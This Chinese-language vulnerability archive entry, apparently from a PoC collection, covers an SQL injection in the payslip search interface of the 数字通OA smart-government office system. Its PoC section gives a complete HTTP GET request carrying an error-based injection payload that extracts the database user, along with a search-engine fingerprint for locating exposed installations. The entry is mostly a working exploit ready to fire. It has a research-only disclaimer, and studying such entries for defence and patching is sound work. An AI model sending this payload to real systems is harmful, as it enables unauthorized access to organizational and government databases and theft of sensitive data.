---
title: 数字通OA-智慧政务接口payslip存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 数字通OA
published: '2024-07-12'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7466.html
biupoc_url: https://poc.biu.life/ti/8KYnv1zzgTxruDUCrI4zfAOleu7ce83EQXWjz8Jqt4q3rFe9Hc8f_MXb8aQrDa0J3cH05oji8Zd3iv2ufnWHeumJ2iW3YUwlvTThezTFZVeCdahPgg
references:
- https://www.ddpoc.com/DVB-2024-7466.html
---

# 数字通OA-智慧政务接口payslip存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8KYnv1zzgTxruDUCrI4zfAOleu7ce83EQXWjz8Jqt4q3rFe9Hc8f_MXb8aQrDa0J3cH05oji8Zd3iv2ufnWHeumJ2iW3YUwlvTThezTFZVeCdahPgg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：数字通OA
- **收录日期**：2024-07-12
- **PoC 状态**：Public

## 描述

中科数字通（北京）科技有限公司全新架构的智慧办公系统，由9大类、50多个主要功能模块构成。旨在为组织单位内部提供全新一代智慧型协同办公系统，数字通指尖云平台-智慧政务存在SQL注入漏洞，可通过SQL注入可获取敏感信息。

## PoC

```http
## 数字通OA-智慧政务接口payslip存在SQL注入漏洞



中科数字通（北京）科技有限公司全新架构的智慧办公系统，由9大类、50多个主要功能模块构成。旨在为组织单位内部提供全新一代智慧型协同办公系统，数字通指尖云平台-智慧政务存在SQL注入漏洞，可通过SQL注入可获取敏感信息。



## hunter



```yaml

app.name="中科数字通 "

```



## poc



```yaml

GET /payslip/search/index/userid/time/time?PayslipUser[user_id]=(SELECT 4050 FROM(SELECT COUNT(*),CONCAT((mid((ifnull(cast(current_user() as nchar),0x20)),1,54)),FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a) HTTP/1.1

Host: xx.xx.xx.xx

User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:109.0) Gecko/20100101 Firefox/117.0

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8

Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2

Accept-Encoding: gzip, deflate

Connection: close

Cookie: GOASESSID=i589f58naalabocmbidup7edl3

Upgrade-Insecure-Requests: 1

```



![img](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202407111952197.png)
```

独立文件：[`pocs/2024/2024_数字通oa-智慧政务接口payslip存在sql注入漏洞.http`](../../pocs/2024/2024_数字通oa-智慧政务接口payslip存在sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-7466.html
